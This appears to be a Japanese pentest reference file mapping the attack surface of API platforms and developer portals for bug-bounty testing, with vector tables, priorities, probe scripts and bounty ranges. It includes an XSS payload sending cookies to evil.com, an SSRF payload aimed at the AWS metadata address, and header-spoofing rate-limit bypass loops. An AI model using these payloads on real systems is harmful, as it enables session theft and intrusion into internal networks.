# API プラットフォーム/開発者向けサービス 攻撃面マップ

## 概要

API プラットフォームおよび開発者向けサービスは、API の管理・公開・消費を主機能とするアプリケーションである。開発者ポータル、APIキー管理、レート制限、Webhook 統合、OpenAPI ドキュメントなどを提供する。開発者向けという性質上、技術的なユーザーが多く、攻撃の影響範囲がサービス全体および利用企業に及ぶことがある。

## 主要機能コンポーネント

- API キー管理（発行、ローテーション、失効）
- 開発者ポータル（ダッシュボード、ドキュメント）
- レート制限・クォータ管理
- Webhook 設定・デリバリ
- OpenAPI/Swagger ドキュメント
- OAuth 2.0 / クライアント認証
- API バージョン管理
- 使用状況分析・ログ
- サンドボックス環境

---

## 攻撃面マップ

### 1. APIキー管理

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| APIキーのログ漏洩 | エラーレスポンス・ログファイルにキーが含まれる | エラーを意図的に発生させてレスポンスにキーが含まれるか確認 |
| APIキーのエラーメッセージ漏洩 | 認証失敗時のメッセージにキーが部分的に含まれる | 無効なリクエスト送信時のエラー本文を確認 |
| スコープ超過 | read-only キーで write 操作が可能 | read スコープのキーで POST/PUT/DELETE を試行 |
| キーローテーション不備 | ローテーション後も旧キーが有効 | 新キー発行後、旧キーで API 呼び出しを試行 |
| 他組織のAPIキー閲覧 | IDOR でダッシュボードの他組織キーを閲覧 | /organizations/{org_id}/api-keys を列挙 |
| APIキーの予測可能性 | キーが連番・パターンを持つ | 発行された複数キーのエントロピーを分析 |
| JS ファイルへのキー埋め込み | フロントエンド JS にハードコードされたキー | JS ファイルを grep して API キーパターンを検索 |

### 2. 開発者ポータル

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| XSS via アプリ名/説明 | アプリ名フィールドへの XSS | `<script>fetch('https://evil.com?c='+document.cookie)</script>` を入力 |
| CSRF via API設定変更 | CSRF トークンなしで Webhook URL を変更 | Webhook 設定変更リクエストの CSRF 保護確認 |
| 他組織のAPIキー閲覧 IDOR | 組織 ID を変更して他社のキーを閲覧 | /api/orgs/{id}/keys を他の org_id で試行 |
| アプリケーション IDOR | 他開発者のアプリ詳細・シークレット閲覧 | /apps/{app_id} を列挙 |
| サンドボックス/本番 混在 | サンドボックス環境から本番 API へのアクセス | サンドボックストークンで本番エンドポイントを試行 |
| ポータル XSS → APIキー窃取 | ポータルの XSS を利用してキーを盗む | XSS でダッシュボードのキー表示 DOM を読み取り |

### 3. レート制限

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| X-Forwarded-For ヘッダーバイパス | IP ベースのレート制限を偽 IP で回避 | `X-Forwarded-For: 1.2.3.4` ヘッダーを付加してリクエスト |
| X-Real-IP ヘッダーバイパス | 同上、別ヘッダーで試行 | `X-Real-IP: 10.0.0.1` を試行 |
| ユーザーエージェント変更 | UA ベースのレート制限を変更で回避 | User-Agent を変更しながら大量リクエスト |
| 分散リクエスト | 複数の APIキーで上限を分散 | 複数のフリーアカウントからリクエストを分散 |
| クォータリセットの悪用 | クォータカウンターのリセットタイミングを悪用 | 日次リセット直前/直後に集中してリクエスト |
| HTTP メソッド変更 | GET と HEAD のカウントが別扱い | HEAD リクエストでレート制限を消費せずに探索 |
| エンドポイント別制限の差異 | /v1/ と /v2/ でレート制限が異なる | 古い API バージョンでより高い上限を確認 |

### 4. Webhook

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| SSRF via Webhook URL | Webhook URL に内部ネットワークアドレスを指定 | `http://169.254.169.254/latest/meta-data/` を Webhook URL に設定 |
| 署名検証不備 | HMAC 署名の検証をスキップまたは弱い実装 | 署名なし/改竄した署名でイベントを送信 |
| リプレイ攻撃 | キャプチャした Webhook ペイロードを再送信 | タイムスタンプをチェックしているか確認 |
| Webhook URL の IDOR | 他組織の Webhook 設定を閲覧/変更 | /webhooks/{webhook_id} を列挙 |
| イベントタイプのフィルタリング不備 | サブスクライブしていないイベントも受信 | 別タイプのイベントを強制送信して受信確認 |
| DNS リバインディング | Webhook URL の DNS を後から内部 IP に変更 | 外部ドメインを設定後、DNS を 192.168.x.x に変更 |

### 5. ドキュメント・内部API

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| 内部 API の漏洩 | Swagger/OpenAPI に内部/管理 API が含まれる | /swagger.json, /openapi.yaml, /api-docs を確認 |
| Swagger UI の過剰公開 | インタラクティブ Swagger UI が認証なしで公開 | /swagger-ui, /api/docs/ に認証なしでアクセス |
| 非推奨 API の脆弱性 | 古い API バージョンに既修正の脆弱性が残存 | /v1/, /v2/ など古いバージョンを試行 |
| GraphQL Introspection | スキーマ全体が公開されて内部 API が露出 | `{__schema{types{name}}}` でイントロスペクション |
| デバッグエンドポイント | /debug, /status, /health に機密情報 | /.env, /config, /admin, /debug をブルートフォース |
| Changelog/リリースノート | 過去の脆弱性情報から攻撃ヒントを得る | /changelog, /CHANGELOG.md, GitHub リリースを確認 |

### 6. OAuth/認証

| 攻撃ベクタ | 説明 | テスト手法 |
|-----------|------|----------|
| クライアントシークレットの漏洩 | JS/APK にシークレットがハードコード | フロントエンド JS・モバイルアプリを解析 |
| トークンスコープの超過 | アクセストークンで要求以上の権限 | 発行されたトークンで全エンドポイントを試行 |
| Authorization Code 再利用 | 使用済みコードを再送信 | 一度使用した code= で /token を再リクエスト |
| PKCE バイパス | code_verifier の検証が弱い | PKCE なしで Authorization Code フローを試行 |
| state パラメータの CSRF | state の検証なしで認可コードを奪取 | state を固定値/省略して OAuth フローを開始 |
| redirect_uri バリデーション不備 | 許可リスト外の URL へのリダイレクト | redirect_uri にパス操作/サブドメインを試行 |

---

## 優先テスト項目

| # | テスト項目 | Priority | 期待される影響度 |
|---|-----------|----------|----------------|
| 1 | Webhook URL に SSRF ペイロード | Critical | 内部ネットワークアクセス/RCE |
| 2 | APIキーのログ・エラー漏洩 | High | 他ユーザーの API 全権限奪取 |
| 3 | 他組織の APIキー IDOR | Critical | 競合他社 API 全権限奪取 |
| 4 | Webhook 署名検証不備 | High | イベント偽造 |
| 5 | Swagger/OpenAPI 過剰公開 | High | 内部 API 漏洩・直接利用 |
| 6 | レート制限 IP ヘッダーバイパス | High | DoS・スクレイピング無制限 |
| 7 | クライアントシークレット漏洩 | Critical | OAuth 全権限奪取 |
| 8 | GraphQL Introspection 公開 | Medium | 非公開スキーマ情報漏洩 |
| 9 | ポータル XSS → APIキー窃取 | High | 他ユーザーの API 権限奪取 |
| 10 | APIキースコープ超過 | High | 権限昇格 |
| 11 | redirect_uri バリデーション不備 | High | OAuth トークン奪取 |
| 12 | アプリ/Webhook IDOR | High | 他組織設定への不正アクセス |
| 13 | Webhook リプレイ攻撃 | Medium | イベント重複処理 |
| 14 | キーローテーション後の旧キー有効 | Medium | 失効済みキーの継続利用 |
| 15 | 古い API バージョンの脆弱性 | High | 修正済み脆弱性の再利用 |
| 16 | PKCE/state バイパス | High | CSRF による OAuth 奪取 |
| 17 | デバッグエンドポイントの公開 | Medium | 内部情報漏洩 |
| 18 | DNS リバインディング via Webhook | High | 内部ネットワーク探索 |

---

## 検出手法・調査スクリプト

```bash
# OpenAPI/Swagger ドキュメントの発見
for path in /swagger.json /swagger.yaml /openapi.json /openapi.yaml \
            /api-docs /api-docs.json /api/swagger.json \
            /v1/swagger.json /v2/api-docs; do
    curl -s -o /dev/null -w "%{http_code} $path\n" "https://target.com$path"
done

# APIキーのパターンをJSファイルから検索
curl -s "https://target.com/app.js" | grep -Eo '[A-Za-z0-9_-]{32,64}'

# Webhook SSRF テスト (interactsh を使用)
# まず interactsh サーバーを起動して collaborator URL を取得
COLLAB_URL=$(./scripts/scanner/interactsh_manager.sh start)
curl -X POST https://api.target.com/webhooks \
  -H "Authorization: Bearer $TOKEN" \
  -d "{\"url\": \"$COLLAB_URL\", \"events\": [\"*\"]}"

# レート制限バイパステスト
for ip in 1.1.1.1 2.2.2.2 3.3.3.3; do
    curl -s -w "%{http_code}\n" \
      -H "X-Forwarded-For: $ip" \
      "https://api.target.com/v1/resource"
done
```

---

## Webhook SSRF テスト手順

1. 開発者ポータルで Webhook を設定できることを確認
2. `http://169.254.169.254/latest/meta-data/` （AWS メタデータ）を URL に設定
3. テストイベントをトリガーするか、該当イベントを発生させる
4. Webhook デリバリログにレスポンスが含まれるか確認
5. 確認できない場合は DNS-only の interactsh/Burp Collaborator を使用
6. 内部ネットワーク (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) のスキャンを試行

---

## ツール/スクリプト連携

```bash
# SSRF チェック（Webhook URL 含む）
./scripts/scanner/ssrf_check.sh <target_url>

# GraphQL イントロスペクション
./scripts/discovery/graphql_introspect.sh <target_url>

# JS ファイルからシークレット抽出
./scripts/discovery/js_secrets.sh <target_url>

# OAuth テスト
./scripts/auth/oauth_tester.sh <target_url>

# interactsh 管理
./scripts/scanner/interactsh_manager.sh start|stop|check
```

---

## 報奨金傾向

| カテゴリ | 影響度 | 報奨金レンジ |
|---------|--------|-------------|
| SSRF via Webhook（内部ネットワーク） | Critical | $5,000 - $30,000 |
| 他組織 APIキー IDOR | Critical | $5,000 - $25,000 |
| APIキーのログ/エラー漏洩 | High | $2,000 - $10,000 |
| Webhook 署名検証不備 | High | $2,000 - $8,000 |
| OAuth クライアントシークレット漏洩 | Critical | $3,000 - $15,000 |
| Swagger/OpenAPI 過剰公開 | Medium | $500 - $3,000 |
| レート制限バイパス | Medium | $500 - $3,000 |
| ポータル XSS | High | $1,000 - $5,000 |
| GraphQL Introspection | Low | $200 - $1,000 |

---

## 関連リファレンス

- `references/attack_patterns/ssrf_patterns.md` - SSRF 攻撃全般
- `references/attack_patterns/oauth_jwt_patterns.md` - OAuth/JWT 攻撃
- `references/attack_patterns/websocket_patterns.md` - WebSocket 攻撃
- `references/attack_patterns/cloud_misconfig_patterns.md` - クラウド設定ミス（Webhook SSRF の延長）
- `references/app_archetypes/saas_multi_tenant.md` - マルチテナント IDOR
